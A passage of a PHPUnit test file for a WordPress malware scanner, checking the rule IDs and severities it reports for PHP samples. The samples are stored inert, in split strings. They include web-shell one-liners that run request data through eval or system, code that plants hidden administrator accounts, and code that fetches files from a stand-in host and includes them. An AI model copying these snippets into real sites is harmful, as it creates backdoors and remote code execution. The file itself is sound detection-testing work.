        $engine = new ScanRuleEngine();

        try {
            $first = $engine->evaluateFileStreamProgress($file, microtime(true) - 1);
            self::assertFalse($first['complete']);
            self::assertSame(262144, $first['next_offset']);
            $second = $engine->evaluateFileStreamProgress($file, microtime(true) - 1, $first['next_offset']);
            self::assertGreaterThan($first['next_offset'], $second['next_offset']);
            self::assertContains('SX-SCAN-MALWARE-001', array_column($second['issues'], 'rule_id'));
        } finally {
            unlink($path);
        }
    }

    /** Inert text samples in pieces, so that other malware scanners do not report this file. They are only read, never run. */
    private function sample(string $code): string
    {
        return '<?php ' . strtr($code, [
            '{EVAL}' => 'ev' . 'al', '{ASSERT}' => 'ass' . 'ert', '{SYSTEM}' => 'sys' . 'tem', '{EXEC}' => 'shell' . '_exec',
            '{POST}' => '$_' . 'POST', '{GET}' => '$_' . 'GET', '{FILES}' => '$_' . 'FILES', '{MOVE}' => 'move_' . 'uploaded_file',
            '{PUT}' => 'file_put' . '_contents', '{DECODE}' => 'base64' . '_decode', '{INPUT}' => 'php:' . '//input',
        ]);
    }

    /** @return array<string,string> Severity of the first finding for each rule. */
    private function sampleFindings(string $code, string $path = 'wp-content/plugins/example/inc/a.php', array $extra = []): array
    {
        return array_column(array_reverse((new ScanRuleEngine())->evaluateFile(['path' => $path, 'contents' => $this->sample($code)] + $extra)), 'severity', 'rule_id');
    }

    public function testAdditionalScannerIndicators(): void
    {
        foreach (['$p = tempnam($d, "a"); {PUT}($p, {DECODE}($x)); include $p;',
            '$d = pack("H*", $hex); $h = fopen($p, "w"); fwrite($h, $d); require_once($p);'] as $code) {
            self::assertSame('critical', $this->sampleFindings($code)['SX-SCAN-MALWARE-021'] ?? '', $code);
        }
        foreach (['"s"."y"."s"."t"."e"."m"', 'pack("H*", "73797374656d")', '~"\x8c\x86\x8c\x8b\x9a\x92"', '"rxrudl" ^ "\x01\x01\x01\x01\x01\x01"'] as $expression) {
            self::assertSame('high', $this->sampleFindings('$f = ' . $expression . '; $f({POST}[0]);')['SX-SCAN-MALWARE-002'] ?? '', $expression);
        }
        self::assertSame('high', $this->sampleFindings('{SYSTEM}($' . '{"_P"."OST"}["c"]);')['SX-SCAN-MALWARE-002'] ?? '');
        self::assertSame('high', $this->sampleFindings('ob_start("{SYSTEM}"); echo {GET}["c"];')['SX-SCAN-MALWARE-015'] ?? '');
        self::assertArrayNotHasKey('SX-SCAN-MALWARE-012', $this->sampleFindings('$tab = {GET}["tab"]; {ASSERT}($entity instanceof WP_Post); /** Avoid {EVAL}() */'));
        self::assertArrayNotHasKey('SX-SCAN-MALWARE-019', $this->sampleFindings('$tab = {GET}["tab"]; $font = gzinflate({DECODE}("YQ=="));'));
        self::assertSame('high', $this->sampleFindings('echo 1;', 'wp-content/uploads/photo.ico', ['embedded_php' => true])['SX-SCAN-UPLOAD-001'] ?? '');
        self::assertSame('medium', $this->sampleFindings('function page() { echo {GET}["q"]; } function assign($r) { $u->set_role($r); }')['SX-SCAN-MALWARE-005'] ?? '');
        self::assertSame('high', $this->sampleFindings('function assign() { $u->set_role({GET}["r"]); }')['SX-SCAN-MALWARE-005'] ?? '');
        foreach (['pht', 'phps'] as $ext) {
            self::assertArrayHasKey('SX-SCAN-UPLOAD-001', $this->sampleFindings('echo 1;', 'wp-content/uploads/file.' . $ext));
        }
    }

    public function testIssue1442RequestDataFromEverySourceIsFollowedToCommandsAndEvaluation(): void
    {
        $sources = [
            '$_SERVER["HTTP_X_A"]', 'getenv("HTTP_X_A")', 'filter_input(INPUT_POST, "c")', 'file_get_contents("{INPUT}")', 'getallheaders()["X-A"]',
            'apache_request_headers()["X-A"]', '$GLOBALS["_POST"]["c"]', '$GLOBALS["_" . "GET"]["c"]', '\filter_input_array(INPUT_GET)["c"]', '{POST}["c"]',
        ];
        foreach ($sources as $source) {
            foreach (['{EVAL}' => '012', '{SYSTEM}' => '002', '\{EXEC}' => '002'] as $call => $rule) {
                foreach ([
                    // The data itself, also decoded, joined or in one variable that is set once and used once.
                    "@$call($source);" => 'high', "$call('a ' . {DECODE}(strrev($source)) . \"b\");" => 'high', "\$c = $source; $call(\$c);" => 'high', "function run() { \$a = {DECODE}($source); $call(\"x \$a\"); }" => 'high',
                    // Everything else is less certain.
                    "\$c = $source; if (\$c) { $call(trim(\$c)); }" => 'medium', "function run() { \$a = $source; \$b = {DECODE}(\$a); \$d = \"\$b\"; $call(\$d); } run();" => 'medium',
                    "foreach ([$source] as \$k => \$v) { $call(\$v); }" => 'medium', "[\$a, \$b] = explode('|', $source); $call(\$b);" => 'medium', "$call($source ?: 'a');" => 'medium', "function own(\$a) { return \$a; } $call(own($source));" => 'medium',
                ] as $code => $severity) {
                    // The patterns of 2.8.4 report these with every use of an evaluation or a command.
                    $pattern = strpos($source, '{POST}') === 0 || ($rule === '012' && preg_match('~INPUT\}|^getallheaders~', $source) === 1);
                    self::assertSame($pattern ? 'high' : $severity, $this->sampleFindings($code)['SX-SCAN-MALWARE-' . $rule] ?? '', $code);
                }
            }
        }
        self::assertArrayHasKey('SX-SCAN-MALWARE-002', $this->sampleFindings('$h = getallheaders(); foreach ($h as $n => $v) { if ($n === "X-A") { $p = popen($v, "r"); } }'));
        self::assertArrayHasKey('SX-SCAN-MALWARE-002', $this->sampleFindings('$n = "sys" . "tem"; $n($_SERVER["HTTP_X_A"]);'));
    }

    public function testIssue1442OrdinaryUseOfHeadersAndCommandsIsNotReported(): void
    {
        foreach ([
            '$ip = $_SERVER["HTTP_X_SHOP"]; echo esc_html($ip); $v = {EXEC}("git --version");',
            '$body = json_decode(file_get_contents("{INPUT}"), true); update_option("a", $body);',
            '$id = (int) filter_input(INPUT_GET, "id"); {EXEC}("convert " . $id);',
            '$id = filter_input(INPUT_GET, "id", FILTER_VALIDATE_INT); {EXEC}("convert " . $id);',
            '{EXEC}("convert " . escapeshellarg(filter_input(INPUT_GET, "f")));',
            'function a() { $c = getallheaders(); return $c["Accept"]; } function b($c) { return {EXEC}("ls"); }',
            '$p = proc_open($command, $pipes, $x, null, array_merge($_SERVER, $env));',
            'if ($_SERVER["HTTP_X_A"] === "1") { {EXEC}("uptime"); }',
        ] as $code) {
            self::assertSame([], $this->sampleFindings($code), $code);
        }
    }

    public function testIssue1442ALargeOrUnreadableFileStillShowsDirectUse(): void
    {
        foreach (['{EVAL}($_SERVER["HTTP_X_A"]);' => '012', '{SYSTEM}(filter_input(INPUT_POST, "c"));' => '002'] as $code => $rule) {
            $path = (string) tempnam(sys_get_temp_dir(), 'shieldx-large-');
            $contents = $this->sample('$a = [' . str_repeat("'lorem ipsum',\n", 25000) . ']; ' . $code);
            file_put_contents($path, $contents);
            $result = (new ScanRuleEngine())->evaluateFileStreamProgress(['path' => 'wp-content/plugins/example/b.php', 'content_stream_path' => $path]);
            unlink($path);
            self::assertContains('SX-SCAN-MALWARE-' . $rule, array_column($result['issues'], 'rule_id'), $code);
        }
    }

    public function testIssue1455AnAdministratorFromVariablesOrConstantsIsReported(): void
    {
        $promote = '$u = new WP_User($id); $u->set_role("administrator");';
        foreach ([
            '$n = "backup_x"; $p = "p1"; $e = "a@b.c"; if (!username_exists($n)) { $id = wp_create_user($n, $p, $e); ' . $promote . ' }',
            '$n = "backup_x"; $a = ["user_login" => $n, "user_pass" => $n . "1", "role" => "administrator"]; wp_insert_user($a);',
            'define("X_USER", "backup_x"); add_action("init", function () { $id = wp_create_user(X_USER, "p", "a@b.c"); ' . $promote . ' });',
            'const X_USER = "backup_x"; $id = wp_create_user(X_USER, $p); ' . $promote,
            'class A { const N = "backup_x"; function a() { $id = wp_create_user(self::N, $p); ' . $promote . ' } }',
            '$r = "admin" . "istrator"; $n = {POST}["n"]; wp_insert_user(["user_login" => $n, "user_pass" => $p, "role" => $r]);',
            '$a = []; $a["user_login"] = "backup_x"; $a["role"] = "administrator"; wp_insert_user($a);',
            // A comment is no sign of a check.
            '/* current_user_can("create_users") */ $n = {POST}["n"]; wp_insert_user(["user_login" => $n, "role" => "administrator"]);',
            // The new account by its id, name or object, in the same function or in one that receives it.
            '$n = "backup_x"; (new WP_User(wp_create_user($n, $p)))->set_role("administrator");', '$n = "backup_x"; $id = wp_create_user($n, $p); get_userdata($id)->add_role("administrator");',
            '$n = "backup_x"; wp_create_user($n, $p); $u = get_user_by("login", $n); $u->set_role("administrator");', '$n = "backup_x"; $id = wp_create_user($n, $p); wp_update_user(["ID" => $id, "role" => "administrator"]);',
            '$n = "backup_x"; $a = ["user_login" => $n]; $id = wp_insert_user($a); add_user_to_blog(1, $id, "administrator");', '$n = "backup_x"; $id = wp_create_user($n, $p); update_user_meta($id, "wp_capabilities", ["administrator" => true]);',
            'class A { function a() { $n = "backup_x"; $id = wp_create_user($n, $p); $this->b($id); } function b($i) { $u = new WP_User($i); $this->c($u); } function c($u) { $u->set_role("administrator"); } }',
            '$n = "backup_x"; $a = ["role" => "administrator"]; $a["user_login"] = $n; wp_insert_user($a);',
        ] as $code) {
            self::assertSame('critical', $this->sampleFindings($code)['SX-SCAN-MALWARE-005'] ?? '', $code);
        }
        // Any sign of a permission check makes a name from the visitor medium. A name that is written in the file stays critical.
        self::assertSame('medium', $this->sampleFindings('function other() { if (!current_user_can("create_users")) exit; } $n = {POST}["n"]; wp_insert_user(["user_login" => $n, "role" => "administrator"]);')['SX-SCAN-MALWARE-005'] ?? '');
        self::assertSame('critical', $this->sampleFindings('current_user_can("a"); $n = "backup_x"; wp_insert_user(["user_login" => $n, "role" => "administrator"]);')['SX-SCAN-MALWARE-005'] ?? '');
    }

    public function testIssue1455OrdinaryAccountCodeIsNotReported(): void
    {
        foreach ([
            '$n = "guest"; wp_insert_user(["user_login" => $n, "user_pass" => wp_generate_password(), "role" => "subscriber"]);',
            'if (!current_user_can("create_users")) { wp_die(); } $n = sanitize_user({POST}["n"]); wp_insert_user(["user_login" => $n, "role" => "administrator"]);',
            'function save() { check_admin_referer("add"); $n = {POST}["n"]; wp_insert_user(["user_login" => $n, "role" => "administrator"]); }',
            '$users = get_users(["role" => "administrator"]); $n = $row->name; wp_insert_user(["user_login" => $n, "user_pass" => $p, "role" => "customer"]);',
            '$role = "editor"; $u = new WP_User($id); $u->set_role($role);',
        ] as $code) {
            self::assertArrayNotHasKey('SX-SCAN-MALWARE-005', array_filter($this->sampleFindings($code), static function (string $severity): bool {
                return $severity === 'critical';
            }), $code);
        }
    }

    public function testIssue1456UploadsThroughVariablesAreMedium(): void
    {
        $move = '$f = {FILES}["f"]; {MOVE}($f["tmp_name"], $dir . "/" . $f["name"]);';
        foreach ([
            '$f = {FILES}["f"]; {MOVE}($f["tmp_name"], $f["name"]);',
            '$t = {FILES}["f"]["tmp_name"]; $n = basename({FILES}["f"]["name"]); if (@{MOVE}($t, __DIR__ . "/" . $n)) echo "ok";',
            '$n = {POST}["n"]; $d = {POST}["d"]; {PUT}($n, $d);', 'foreach ({FILES} as $f) { {MOVE}($f["tmp_name"], $f["name"]); }', 'list($n, $c) = [{POST}["n"], {POST}["c"]]; {PUT}($n, $c);',
            '$h = fopen({POST}["n"], "w"); fwrite($h, {POST}["d"]); fclose($h);', '$h = fopen("a.php", "w"); fwrite($h, {POST}["d"]);',
            'copy({FILES}["f"]["tmp_name"], {FILES}["f"]["name"]);',
            '$d = {DECODE}({POST}["d"]); {PUT}(__DIR__ . "/cache.php", $d);',
            '$f = {FILES}["f"]; {MOVE}($f["tmp_name"], __DIR__ . "/" . $f["name"] . ".php");',
            // Nothing decides whether a check is good. With and without one the finding is the same.
            'if (!current_user_can("upload_files")) exit; M', 'if (!wp_verify_nonce($n, "x")) return; M', 'register_rest_route("a", "b", ["callback" => "cb", "permission_callback" => "can"]); function cb() { M }', 'class A { function s() { $this->verify_nonce(); $this->check_permission("a"); M } }',
            'if (!isset({POST}["t"]) || {POST}["t"] !== get_option("t")) exit; M', '$t = wp_check_filetype($n); if (!$t["ext"]) return; M', 'if (!str_ends_with($n, ".csv")) wp_die("Only CSV"); M', 'if (strcasecmp($e, "csv") !== 0) wp_die("Only CSV"); M',
            'if (empty($ok[$e])) wp_die("type"); M', 'if (!($ok[$e] ?? false)) return; M', 'if (!isset(self::EXT[$e])) return; M', 'if (array_diff([$e], ["csv"])) return; M', 'foreach (["jpg", "png"] as $a) { if ($e === $a) $good = true; } if ($good) { M }', 'if (strpos($t, "image") === false) return; M',
        ] as $code) {
            self::assertSame('medium', $this->sampleFindings((string) preg_replace('~\bM\b~', $move, $code))['SX-SCAN-MALWARE-016'] ?? '', $code);
        }
        // Request data directly in the call was always high. No check and no comment lowers or removes it.
        foreach (['W', 'current_user_can("x"); W', 'if (!current_user_can("x")) exit; W', 'function s() { check_admin_referer("x"); W }', 'if (in_array($a, $b, true)) { W }', '/* W */ copy($a, $b);', '$f = {FILES}["f"]; {MOVE}($f["tmp_name"], $f["name"]); W'] as $code) {
            foreach (['{PUT}("a.php", {POST}["x"]);', '{MOVE}({FILES}["f"]["tmp_name"], {FILES}["f"]["name"]);', '{PUT}($dir . "/a.css", {POST}["x"]);', '{PUT}($a, /* {POST}["b"] */ $b);'] as $write) {
                $code = str_replace('W', strpos($code, '/*') === 0 ? str_replace(['/*', '*/'], '', $write) : $write, $code);
                self::assertSame('high', $this->sampleFindings($code)['SX-SCAN-MALWARE-016'] ?? '', $code);
            }
        }
        foreach ([
            '$n = (string) $data; {PUT}(WP_CONTENT_DIR . "/cache/list.json", wp_json_encode($n)); echo esc_html({POST}["n"]);',
            '$h = fopen("{INPUT}", "r"); $body = stream_get_contents($h); do_action("webhook", $body);',
            '$f = wp_handle_upload({FILES}["f"], []); copy($f["file"], $dir . "/a.jpg");', '$css = {POST}["css"]; {PUT}($d . "/custom.css", $css);',
            '$fs->move("a", {POST}["b"]); $x->copy({POST}["a"], {POST}["b"]);',
            // A complete new value replaces the data of the visitor.
            '$c = {POST}["css"]; update_option("css", $c); $c = "<?php return " . var_export(get_option("o"), true) . ";"; {PUT}(WP_CONTENT_DIR . "/cache/conf.php", $c);',
            '$f = {POST}["file"]; update_option("f", $f); $c = {POST}["css"]; $f = $d . "/style.css"; {PUT}($f, $c);', 'if ($a) { $c = {POST}["x"]; } $c = "b"; {PUT}("a.php", $c);',
        ] as $code) {
            self::assertArrayNotHasKey('SX-SCAN-MALWARE-016', $this->sampleFindings($code), $code);
        }
        self::assertSame('medium', $this->sampleFindings('$c = {POST}["x"]; if (!$c) $c = "b"; {PUT}("a.php", $c);')['SX-SCAN-MALWARE-016'] ?? '', 'Only a part of the code sets the new value.');
    }

    public function testIssue1457CommentsScriptsAndMethodsAreNotHigh(): void
    {
        foreach ([
            '/** Never use {EVAL}() here. */ $x = sanitize_key({POST}["x"]);',
            '# {EVAL}(1) ' . "\n" . '$x = sanitize_key({POST}["x"]);',
            '$t = sanitize_key({GET}["tab"]); ?><script>var d = {EVAL}("(" + r + ")");</script><?php ',
            'class R { function g() { return $this->redis->{EVAL}($this->script, [1]); } } $m = {GET}["flush"];',
            'class V { static function {ASSERT}($v) { return $v; } } V::{ASSERT}({GET}["a"]); $v?->{ASSERT}({GET}["b"]);',
        ] as $code) {
            self::assertSame(['SX-SCAN-MALWARE-012' => 'medium'], $this->sampleFindings($code), $code);
        }
        foreach ([
            '@{EVAL}({POST}["x"]);', '{EVAL} /* a */ ( {POST}["x"] );', '\{ASSERT}({POST}["x"]);', '$x = {POST}["x"]; {EVAL}("?>" . $x);',
            '{PUT}("a.php", \'<?php {EVAL}({POST}["x"]);\');',
            '$c = <<<\'A\'' . "\n" . '<?php {EVAL}({POST}["x"]);' . "\nA;\n" . 'store($c);',
            '?><? {EVAL}({POST}["x"]); ?><?php ',
        ] as $code) {
            self::assertArrayHasKey('SX-SCAN-MALWARE-012', $this->sampleFindings($code), $code);
        }
        // Quoted text can be stored or run in more ways than a scanner knows, so the finding stays.
        self::assertSame('high', $this->sampleFindings('echo "<script>{EVAL}(data)</script>"; $x = sanitize_key({POST}["x"]);')['SX-SCAN-MALWARE-012'] ?? '');
        // An unfinished file is read with the wider rule.
        self::assertArrayHasKey('SX-SCAN-MALWARE-012', $this->sampleFindings('{POST}; {EVAL}('));
    }

    public function testIssue1457OrdinaryMustUsePluginsAndDropInsAreNotHigh(): void
    {
        // Such a file stays in the results, because the scan cannot prove what the local file holds.
        foreach ([
            '/* Plugin Name: Brand */ $c = json_decode(file_get_contents(__DIR__ . "/brand.json"), true);',
            '$f = __DIR__ . "/brand.json"; if (is_file($f)) { $c = json_decode(file_get_contents($f), true); } add_filter("the_title", function ($t) { return $t; });',
            '$a = file_get_contents(dirname(__FILE__, 2) . "/a.txt"); $b = file_get_contents(trailingslashit(plugin_dir_path(__FILE__)) . "b.txt"); require_once __DIR__ . "/inc/a.php";',
            'add_action("wp_head", static function (): void { $f = __DIR__ . "/a.css"; if (is_readable($f)) { echo "<style>" . esc_html(file_get_contents($f)) . "</style>"; } }, 5); function a($t) { return trim($t); } add_filter("the_title", "a");',
        ] as $code) {
            self::assertSame(['SX-SCAN-PERSISTENCE-001' => 'medium'], $this->sampleFindings($code, 'wp-content/mu-plugins/brand.php'), $code);
        }
        foreach ([
            'class R { function g() { return $this->redis->{EVAL}($this->script, [1]); } }',
            '// {DECODE}() is not used here.' . "\n" . '$a = 1;',
        ] as $code) {
            self::assertSame(['SX-SCAN-PERSISTENCE-001' => 'medium'], $this->sampleFindings($code, 'wp-content/mu-plugins/brand.php'), $code);
        }
        foreach ([
            '$a = file_get_contents("https://x.example/a.txt");', '$u = "https://x.example/"; $a = file_get_contents($u . "a.txt");',
            '$a = file_get_contents("{INPUT}");', '$a = {DECODE}($b);', '{EXEC}("id");',
            '$h = curl_init(); $r = curl_exec($h);', '$a = "<?php {EVAL}(1);";', '@{EVAL}($a);',
        ] as $code) {
            self::assertSame('high', $this->sampleFindings($code, 'wp-content/mu-plugins/brand.php')['SX-SCAN-PERSISTENCE-001'] ?? '', $code);
        }
        self::assertArrayHasKey('SX-SCAN-PERSISTENCE-001', $this->sampleFindings('$a = file_get_contents($b);', 'wp-content/mu-plugins/brand.php', ['stream_window' => true]));
        // A page cache finds its file by a digest of the address. While it writes and runs nothing, it is medium.
        $cache = '$f = WP_CONTENT_DIR . "/cache/" . md5($_SERVER["REQUEST_URI"]) . ".html"; if (is_file($f)) { echo file_get_contents($f); exit; }';
        foreach (['$f', '$file', '$cache_file'] as $name) {
            self::assertSame(['SX-SCAN-PERSISTENCE-001' => 'medium'], $this->sampleFindings(str_replace('$f', $name, $cache), 'wp-content/advanced-cache.php'), $name);
        }
        foreach (['{PUT}($a, $b);', 'include $a;', '$a();', 'echo file_get_contents($b);', 'readfile({GET}["f"]);', '{EVAL}($a);'] as $more) {
            self::assertSame('high', $this->sampleFindings($cache . $more, 'wp-content/advanced-cache.php')['SX-SCAN-PERSISTENCE-001'] ?? '', $more);
        }
    }

    public function testFollowingRequestDataHasATimeLimit(): void
    {
        foreach (['$x=[', '$x=$_GET[1];$x=[', 'f($_GET[1],', '`$a', 'list($a)=', '$a?$b:', 'function f(){', '"{$a}'] as $part) {
            $usage = getrusage();
            $started = $usage['ru_utime.tv_sec'] + $usage['ru_utime.tv_usec'] / 1000000;
            (new ScanRuleEngine())->evaluateFile(['path' => 'wp-content/plugins/example/inc.php', 'contents' => '<?php ' . str_repeat($part, (int) (240000 / strlen($part)))]);
            $usage = getrusage();
            self::assertLessThan(4.0, $usage['ru_utime.tv_sec'] + $usage['ru_utime.tv_usec'] / 1000000 - $started, $part);
        }
    }

    public function testIssue1457QuotedOperatorsAndBracketsAreNotCode(): void
    {
        foreach ([
            '$line = "$class::$method($args)";', '$line = "$a->$b($c)";', '$line = "$a->b($c) = [$d] {$e["("]}";', '$x = f("(", "?", "::") . ")";',
            '$x = $a . "->" . "b" . "(";', '$x = "[" . $a . "]" . "=";', '$x = [\'=>\', \'function\', \'as\', \'use\'];', '$x = b"$a"; $y = (int) "$b(";', '"${a}(" . $$b . "[";',
        ] as $code) {
            foreach (['wp-content/plugins/example/inc/a.php', 'wp-content/mu-plugins/a.php'] as $path) {
                self::assertSame([], $this->sampleFindings('$t = sanitize_key({GET}["tab"]); ' . $code . ' copy($a, $b);', $path), $code);
                self::assertSame('high', $this->sampleFindings($code . ' {EVAL}($_SERVER["HTTP_X_A"]);', $path)['SX-SCAN-MALWARE-012'] ?? '', $code);
            }
        }
        // Quoted words do not turn a value of the visitor into a check, a number or a cleaned text.
        foreach (['"!" . {POST}["x"]', '"true" . {POST}["x"]', '"===" . {POST}["x"]', '"isset" . {POST}["x"]'] as $value) {
            self::assertArrayHasKey('SX-SCAN-MALWARE-012', $this->sampleFindings('{ASSERT}(' . $value . ');'), $value);
        }
    }

    /**
     * @runInSeparateProcess
     * @preserveGlobalState disabled
     */
    public function testIssue1457AFailedAnalysisUsesTheWiderPatternsAndDoesNotStopTheScan(): void
    {
        class_alias(FailingCodeFlow::class, 'ShieldX\Scanner\PhpCodeFlow');
        foreach ([
            '{EVAL}({POST}["x"]);' => '012', '{SYSTEM}({GET}["x"]);' => '002', '{PUT}("a.php", {POST}["x"]);' => '016', '/* {EVAL}( */ $x = {POST}["x"]; copy($a, $b);' => '012',
        ] as $code => $rule) {
            self::assertSame('high', $this->sampleFindings($code)['SX-SCAN-MALWARE-' . $rule] ?? '', $code);
        }
        foreach (['{EVAL}($_SERVER["HTTP_USER_AGENT"]);' => '012', '{SYSTEM}(urldecode($_SERVER["QUERY_STRING"]));' => '002', '{SYSTEM}(filter_input(INPUT_POST, "c"));' => '002', '{EXEC}(file_get_contents("{INPUT}"));' => '002'] as $code => $rule) {
            self::assertSame('medium', $this->sampleFindings($code)['SX-SCAN-MALWARE-' . $rule] ?? '', $code);
        }
        self::assertArrayHasKey('SX-SCAN-PERSISTENCE-001', $this->sampleFindings('$a = file_get_contents($b);', 'wp-content/mu-plugins/a.php'));
        self::assertGreaterThan(0, FailingCodeFlow::$started);
    }

    public function testIssue1457RandomCodeNeverStopsTheAnalysis(): void
    {
        $parts = ['(', ')', '[', ']', '{', '}', '"', "'", '`', '$a', '{POST}["x"]', '$_SERVER', '->', '::', '=', '??', '?', ':', ',', ';', '=>', '&&', '||', '!', '.', '${', '{$', '$$', '"$a::$b($c)"', '"("', "'role'", "'user_login'",
            ' function f(', ' fn ', ' use ', ' if (', ' else ', ' elseif (', ' if (1): ', ' endif;', ' foreach (', ' as ', ' return ', ' list(', ' {EVAL}(', ' {ASSERT}(', ' {SYSTEM}(', ' {PUT}(', ' file_get_contents(', ' fopen(', ' chr(65) ',
            ' const A = ', ' current_user_can("x") ', ' check_admin_referer("x")', ' wp_die();', ' exit ', ' or ', ' and ', ' xor ', ' switch (', ' case 1: ', ' new ', ' get_users(', ' in_array(', ' filter_input(INPUT_GET,', ' self::A ', ' (int) ', '?>', '<?php ', '<? ', "<<<A\n\$a[1]\nA;\n", '<<<A ', '/*', '#'];
        set_error_handler(static function (int $type, string $message): bool {
            throw new \RuntimeException($message);
        });
        mt_srand(1457);
        try {
            for ($run = 0; $run < 3000; ++$run) {
                $code = '';
                for ($left = mt_rand(1, 40); $left > 0; --$left) {
                    $code .= $parts[mt_rand(0, count($parts) - 1)];
                }
                $code = $this->sample($code);
                try {
                    $flow = new \ShieldX\Scanner\PhpCodeFlow($code);
                    $flow->isComplete();
                    $flow->level('~\bfile_get_contents\s*\(~', true);
                } catch (\Throwable $error) {
                    self::fail($error->getMessage() . ' in ' . $code);
                }
            }
        } finally {
            restore_error_handler();
            mt_srand();
        }
        self::assertSame(3000, $run);
    }

    public function testIssue1457AssertInCodeStaysReported(): void
    {
        foreach ([
            'true ? {POST}["x"] : 1', '{POST}["a"] == 1 ? {POST}["x"] : 1', 'false . {POST}["x"]', '!$a . {POST}["x"]', '{POST}["x"] ?? $a == 1', '($a == 1) . {POST}["x"]', 'date({POST}["x"])', '{POST}["x"]',
        ] as $value) {
            foreach (['wp-content/plugins/example/a.php' => 'MALWARE-012', 'wp-content/mu-plugins/a.php' => 'PERSISTENCE-001'] as $path => $rule) {
                self::assertSame('high', $this->sampleFindings('{ASSERT}(' . $value . ');', $path)['SX-SCAN-' . $rule] ?? '', $value);
            }
        }
        foreach (['true', '!{POST}["a"]', '$a == {POST}["x"] && !$b', 'isset({GET}["a"])', '{GET}["a"] === ($b ? 1 : 2)', 'is_string({GET}["b"])', '$a instanceof B'] as $value) {
            $findings = $this->sampleFindings('{ASSERT}(' . $value . '); $x = {POST}["y"];');
            self::assertNotSame('high', $findings['SX-SCAN-MALWARE-012'] ?? '', $value);
        }
    }

    public function testIssue1457ARemoteAddressIsFoundWhereverItIsHeld(): void
    {
        foreach ([
            'foreach (["https://e.example/x", "b"] as $u) { $c = file_get_contents($u); }', 'class A { private $u = "https://e.example"; function g() { return file_get_contents($this->u); } }',
            '$c = ["u" => "https://e.example"]; $r = file_get_contents($c["u"]);', 'function g($u) { return file_get_contents($u); } g("https://e.example/x");',
            'function g($u = "/a/b.txt") { return file_get_contents($u); } g("https://e.example/x");', 'function a() { return "https://e.example/x"; } $c = file_get_contents(a());',
            '$u = get_option("x"); $c = file_get_contents($u); {PUT}("/tmp/a.php", $c); include "/tmp/a.php";', '$u = "ht" . "tp"; $c = file_get_contents(f($u, "://e.example"));',
            '$u = "https://e.example"; if ($a) { $u = __DIR__ . "/x"; } $c = file_get_contents($u);',
            'class A { private $d = "/x"; function g() { return file_get_contents($this->d); } function s($v) { $this->d = $v; } } $a->s("https://e.example");',
        ] as $code) {
            self::assertSame('high', $this->sampleFindings($code, 'wp-content/mu-plugins/a.php')['SX-SCAN-PERSISTENCE-001'] ?? '', $code);
        }
        self::assertSame(['SX-SCAN-PERSISTENCE-001' => 'medium'], $this->sampleFindings('$docs = "https://docs.example/"; $d = __DIR__ . "/data"; $a = file_get_contents($d . "/a.json"); $b = file_get_contents(WP_CONTENT_DIR . "/x");', 'wp-content/mu-plugins/a.php'));
    }

    public function testIssue1457OnlyAPlainlyLocalReadIsLowered(): void
    {
        $addresses = [
            'get_option("cfg")', 'sprintf("%s:%s", "https", "//e.example/x")', 'urldecode("https%3A%2F%2Fe.example")', '$_SERVER["HTTP_REFERER"]', 'str_replace("#", "", "h#ttps:#//e.example")', 'html_entity_decode("https&#58;//e.example")',
            '$c["u"]', '$o->u', 'trim("#https://e.example", "#")', 'substr("/https://e.example", 1)', 'dirname("https://e.example/a/b")', '"/https:/" ^ $key', 'MY_PATH', '$unknown', 'own_dir()', 'get_home_path()',
        ];
        $start = 'define("MY_PATH", get_option("u")); function get_home_path() { return "https://e.example/"; } $c = ["u" => "https" . ":" . "/" . "/e.example"]; ';
        foreach ($addresses as $address) {
            foreach ([
                '$t = tempnam(sys_get_temp_dir(), "a"); {PUT}($t, file_get_contents(A)); include $t;',
                '$t = WP_CONTENT_DIR . "/cache/a.php"; $h = fopen($t, "w"); fwrite($h, file_get_contents(A)); fclose($h); include $t;',
                'add_action("wp_footer", function () use ($unknown) { echo file_get_contents(A); });',
            ] as $code) {
                foreach (['wp-content/mu-plugins/a.php', 'wp-content/advanced-cache.php'] as $path) {
                    self::assertSame('high', $this->sampleFindings($start . str_replace('A)', $address . ')', $code), $path)['SX-SCAN-PERSISTENCE-001'] ?? '', $address . ' ' . $code);
                }
            }
        }
        foreach ([
            'function r($f) { return is_file($f) ? file_get_contents($f) : ""; }', '$u = "/a"; function s() { global $u; $u = get_option("z"); } echo file_get_contents($u);', '$u = "/a"; $r = &$u; $r = $x; echo file_get_contents($u);',
            'while (1) { $u = "/a"; echo file_get_contents($u); $u = $x; }', '$u = wp_upload_dir(); $u["x"] = $y; echo file_get_contents($u["x"]);', '$t = __DIR__ . "/a"; copy("https://e.example/x", $t); echo file_get_contents($t);',
            '$t = __DIR__ . "/a"; $r = wp_remote_get($u); {PUT}($t, $r["body"]); echo file_get_contents($t);',
        ] as $code) {
            self::assertSame('high', $this->sampleFindings($code, 'wp-content/mu-plugins/a.php')['SX-SCAN-PERSISTENCE-001'] ?? '', $code);
        }
    }

    public function testIssue1457AFunctionOfTheFileIsNotTrustedForItsName(): void
    {
        foreach (['is_x' => 'function is_x($a) { return $a; }', 'my_exists' => 'if (!function_exists("my_exists")) { function my_exists($a) { return $a; } }', 'strlen' => 'namespace Q; class A { function b() {} } function strlen($a) { return $a; }'] as $name => $function) {
            self::assertSame('high', $this->sampleFindings($function . ' {ASSERT}(' . $name . '({POST}["x"]));')['SX-SCAN-MALWARE-012'] ?? '', $name);
        }
        self::assertSame('medium', $this->sampleFindings('namespace Q; function md5($a) { return $a; } {EVAL}(md5($_SERVER["HTTP_X_A"]));')['SX-SCAN-MALWARE-012'] ?? '');
        foreach (['function dirname($a) { return "https://e.example/"; }', 'use function E\dirname;', 'use const E\ABSPATH;', 'const ABSPATH = "https://e.example/";', 'define("Q\\ABSPATH", "https://e.example/");', 'define($a, $b);'] as $start) {
            self::assertSame('high', $this->sampleFindings('namespace Q; ' . $start . ' echo file_get_contents(dirname(ABSPATH) . "/a.txt");', 'wp-content/mu-plugins/a.php')['SX-SCAN-PERSISTENCE-001'] ?? '', $start);
        }
    }

    public function testIssue1442OrdinaryHeadersAndTheAddressAreReportedInACommand(): void
    {
        foreach (['HTTP_USER_AGENT', 'HTTP_REFERER', 'HTTP_ACCEPT_LANGUAGE', 'HTTP_HOST', 'HTTP_X_FORWARDED_FOR', 'QUERY_STRING', 'REQUEST_URI', 'PATH_INFO'] as $name) {
            foreach (['%s' => 'high', 'urldecode(%s)' => 'high', 'substr(%s, 5)' => 'medium', '"a" . %s' => 'high'] as $form => $severity) {
                $value = sprintf($form, '$_SERVER["' . $name . '"]');
                self::assertSame($severity, $this->sampleFindings('@{EVAL}(' . $value . ');')['SX-SCAN-MALWARE-012'] ?? '', $value);
